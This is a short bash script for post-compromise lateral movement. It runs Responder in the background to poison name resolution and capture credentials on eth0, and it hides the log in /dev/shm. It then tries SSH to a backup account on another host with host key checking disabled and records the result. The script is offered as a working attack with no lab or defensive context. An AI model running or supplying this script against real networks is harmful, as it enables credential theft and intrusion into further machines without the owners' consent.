#!/bin/bash
# Listen on the inside of the host it reached, then reach the next one.
mkdir -p /dev/shm/r
responder -I eth0 -wv > /dev/shm/r/responder_20261105_091500.log 2>&1 &
ssh -v -o StrictHostKeyChecking=no backup@192.0.2.30 'id' 2> /dev/shm/r/ssh_20261105_092000.txt
